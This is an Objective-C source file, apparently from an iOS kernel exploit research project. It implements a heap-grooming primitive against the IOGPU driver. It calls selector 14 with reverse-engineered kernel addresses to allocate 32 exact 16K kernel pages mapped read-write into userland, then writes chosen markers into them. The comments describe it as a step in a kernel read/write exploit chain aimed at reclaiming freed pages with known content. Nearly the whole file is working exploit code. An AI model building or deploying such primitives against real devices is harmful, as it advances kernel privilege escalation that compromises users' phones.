//
//  P195NqGroom.m — the IOGPU notification-queue page-exact groom (note 296 §65).
//
//  ABI decoded from the 24C65 IOGPU carve (out/rc/P195_QUEUECREATE_ABI.md):
//  - The notification-queue create is DEVICE-USER-CLIENT SELECTOR 14 with
//    TWO SCALARS (NOT the sel-6/0x410 struct door, which is command-queue
//    create — that door's out[1] "leak" was cmdqueue+0x550, explained).
//  - Wrapper 0xfffffe000a0a707c (a PAC-auth fn pointer in both method
//    tables, sel 14, in=2 scalars, out=0x10 struct) -> tail-jumps
//    IOGPUDevice::create_notificationqueue 0xfffffe000a0c54f8.
//  - scalarInput[0] = numEntries in [1,0x2000]; scalarInput[1] = entrySize
//    in [1,0x28]. Kernel buffer = IOSharedDataQueue, capacity=(N+1)*(E+4),
//    allocation page-rounded to 16K granules.
//  - EXACT ONE-PAGE CONFIG: N=0x1fd, E=0x1c -> capacity 0x3FC0 -> alloc
//    exactly 0x4000 (one 16K page).
//  - Output struct: { u64 dataQueueMem (userland-mapped data queue),
//                     u32 queueId }.
//  - Bonus from the decode: sel 44 = set_io_notification_queue.
//
//  THIS PROBE (one tap, read-verify only, panic-free by construction —
//  every call is a well-validated create):
//    S1: open the IOGPU device user client (b1b2's proven door).
//    S2: ABI verification — sel 14 with the classic shape (0x5ff, 0x1c ->
//        0xC000 capacity, 0x10000 alloc) and the EXACT-PAGE shape
//        (0x1fd, 0x1c -> one 16K page). Log kr, dataQueueMem, queueId.
//    S3: the groom census — create N=32 exact-page queues, hold them,
//        read each mapped data queue's first 16 bytes (the IODataQueue
//        header: head/tail/size — read-only sanity), log all ids+maps.
//    S4: fill arm — write a marker into each held queue's mapped memory
//        (userland RW is the point of this primitive: known-content
//        kernel-side 16K pages). Close the connection at the end (frees).
//
//  Role in the chain: the deterministic kernel-side allocation groom the
//  p194 hunt needs (bias freed-page re-take toward known-content pages)
//  and step one of the ios-krw2 "WeirdTrick" allocator. hasKread stays NO
//  (kread32 gate). One tap per force-quit.
//

#import "P195NqGroom.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <mach/mach.h>
#import <mach/mach_init.h>
#import <fcntl.h>
#import <unistd.h>

#define P195_BUILD @"p195-nq-groom-v1"
#define P195_SEL_NQ_CREATE 14
#define P195_SEL_SET_NQ 44
#define P195_N_HELD 32

typedef mach_port_t io_service_t;
typedef mach_port_t io_connect_t;

@implementation P195NqGroom

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p195_nq_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); fcntl(lfd, F_FULLFSYNC); }
    };

    L([NSString stringWithFormat:@"=== p195 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P195_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"NQ GROOM: sel-14 scalar ABI (0x1fd,0x1c = exactly ONE 16K kernel page with a "
      @"userland RW mapping). Read-verify + fill only; every call is a validated create.");
    L(@"ABI source: out/rc/P195_QUEUECREATE_ABI.md (wrapper 0xfffffe000a0a707c, "
      @"create_notificationqueue 0xfffffe000a0c54f8; sel 44 = set_io_notification_queue).");

    /* symbols */
    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    CFDictionaryRef (*pMatch)(const char *) = (CFDictionaryRef (*)(const char *))dlsym(iokit, "IOServiceMatching");
    io_service_t (*pGet)(mach_port_t, CFDictionaryRef) = (io_service_t (*)(mach_port_t, CFDictionaryRef))dlsym(iokit, "IOServiceGetMatchingService");
    kern_return_t (*pOpen)(io_service_t, task_t, uint32_t, io_connect_t *) = (kern_return_t (*)(io_service_t, task_t, uint32_t, io_connect_t *))dlsym(iokit, "IOServiceOpen");
    kern_return_t (*pRel)(io_service_t) = (kern_return_t (*)(io_service_t))dlsym(iokit, "IOObjectRelease");
    kern_return_t (*pClose)(io_connect_t) = (kern_return_t (*)(io_connect_t))dlsym(iokit, "IOServiceClose");
    kern_return_t (*pCall)(io_connect_t, uint32_t, const uint64_t *, uint32_t,
                           void *, size_t, void *, uint32_t *, void *, size_t *) =
        (kern_return_t (*)(io_connect_t, uint32_t, const uint64_t *, uint32_t,
                           void *, size_t, void *, uint32_t *, void *, size_t *))dlsym(iokit, "IOConnectCallMethod");
    mach_port_t *pMain = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
    if (!pMain) pMain = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
    if (!pMatch || !pGet || !pOpen || !pRel || !pClose || !pCall || !pMain) {
        L(@"STOP: symbol resolution failed");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S1: the IOGPU device user client (b1b2's proven door) ---- */
    io_service_t svc = pGet(*pMain, pMatch("IOGPU"));
    io_connect_t uc = 0;
    kern_return_t kr = svc ? pOpen(svc, mach_task_self_, 1, &uc) : 1;
    if (svc) pRel(svc);
    L([NSString stringWithFormat:@"S1: IOGPU service=%u open kr=0x%x uc=0x%x",
       svc, kr, uc]);
    if (kr != 0 || !uc) {
        L(@"STOP: no IOGPU device user client");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S2: ABI verification on two shapes ---- */
    L(@"--- S2: ABI verification (sel 14, 2 scalars, 16B struct out) ---");
    struct { uint64_t dataQueueMem; uint32_t queueId; uint32_t pad; } out;
    struct { uint64_t n, e; } in;
    int okClassic = 0, okPage = 0;
    {
        in.n = 0x5ff; in.e = 0x1c;   /* capacity 0xC000 -> alloc 0x10000 */
        size_t osz = sizeof out;
        memset(&out, 0, sizeof out);
        kr = pCall(uc, P195_SEL_NQ_CREATE, (uint64_t *)&in, 2, NULL, 0, NULL, NULL, &out, &osz);
        L([NSString stringWithFormat:@"  classic (0x5ff,0x1c): kr=0x%x mem=0x%llx id=0x%x",
           kr, (unsigned long long)out.dataQueueMem, out.queueId]);
        okClassic = (kr == 0 && out.dataQueueMem != 0);
    }
    {
        in.n = 0x1fd; in.e = 0x1c;   /* capacity 0x3FC0 -> alloc exactly 0x4000 */
        size_t osz = sizeof out;
        memset(&out, 0, sizeof out);
        kr = pCall(uc, P195_SEL_NQ_CREATE, (uint64_t *)&in, 2, NULL, 0, NULL, NULL, &out, &osz);
        L([NSString stringWithFormat:@"  exact-page (0x1fd,0x1c): kr=0x%x mem=0x%llx id=0x%x",
           kr, (unsigned long long)out.dataQueueMem, out.queueId]);
        okPage = (kr == 0 && out.dataQueueMem != 0);
    }
    L([NSString stringWithFormat:@"S2: classic=%d exact-page=%d (the ABI is %@)",
       okClassic, okPage, okPage ? @"CONFIRMED on this SKU" : @"NOT confirmed — record the errnos"]);

    /* ---- S3: the groom census — N exact-page queues, held ---- */
    L([NSString stringWithFormat:@"--- S3: groom census (%d exact-page queues, held) ---", P195_N_HELD]);
    uint64_t heldMem[P195_N_HELD];
    uint32_t heldId[P195_N_HELD];
    int held = 0;
    for (int i = 0; i < P195_N_HELD; i++) {
        in.n = 0x1fd; in.e = 0x1c;
        size_t osz = sizeof out;
        memset(&out, 0, sizeof out);
        kr = pCall(uc, P195_SEL_NQ_CREATE, (uint64_t *)&in, 2, NULL, 0, NULL, NULL, &out, &osz);
        if (kr != 0 || !out.dataQueueMem) {
            L([NSString stringWithFormat:@"  create[%d] kr=0x%x — stopping the census", i, kr]);
            break;
        }
        heldMem[held] = out.dataQueueMem;
        heldId[held] = out.queueId;
        held++;
        /* read-only sanity: the IODataQueue header (head/tail/bufferSize) */
        volatile uint64_t *q = (volatile uint64_t *)out.dataQueueMem;
        if (i < 4)
            L([NSString stringWithFormat:@"  nq[%d] id=0x%x mem=0x%llx head=%llu tail=%llu",
               i, out.queueId, (unsigned long long)out.dataQueueMem,
               (unsigned long long)q[0], (unsigned long long)q[1]]);
    }
    L([NSString stringWithFormat:@"S3: held %d/%d exact-page queues", held, P195_N_HELD]);

    /* ---- S4: the fill arm — known content into every held page ---- */
    if (held > 0) {
        L(@"--- S4: fill arm (marker into every held queue's mapped page) ---");
        int filled = 0;
        for (int i = 0; i < held; i++) {
            volatile uint64_t *q = (volatile uint64_t *)heldMem[i];
            q[4] = 0xC195000000000000ull | (uint64_t)heldId[i] | ((uint64_t)heldId[i] << 24);
            filled++;
        }
        __sync_synchronize();
        /* read back two to verify the mapping is RW */
        int verified = 0;
        for (int i = 0; i < held && i < 4; i++) {
            volatile uint64_t *q = (volatile uint64_t *)heldMem[i];
            uint64_t expect = 0xC195000000000000ull | (uint64_t)heldId[i] | ((uint64_t)heldId[i] << 24);
            BOOL okq = (q[4] == expect);
            L([NSString stringWithFormat:@"  nq[%d] id=0x%x rw-verify=%@", i, heldId[i],
               okq ? @"YES (userland RW confirmed)" : @"NO"]);
            if (okq) verified++;
        }
        L([NSString stringWithFormat:@"S4: filled=%d rw-verified=%d — the groom primitive is %s "
           @"(kernel-side exact-16K pages, chosen content, held). Next: churn these into the "
           @"p194 hunt's freed-page window.",
           filled, verified, verified > 0 ? "LIVE on this SKU" : "not yet proven RW"]);
    }

    /* teardown: closing the connection frees every held queue */
    pClose(uc);
    L(@"teardown: connection closed (the held queues are freed — the groom is repeatable).");
    L(@"hasKread=NO. The groom is infrastructure, not a read. One tap per force-quit.");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
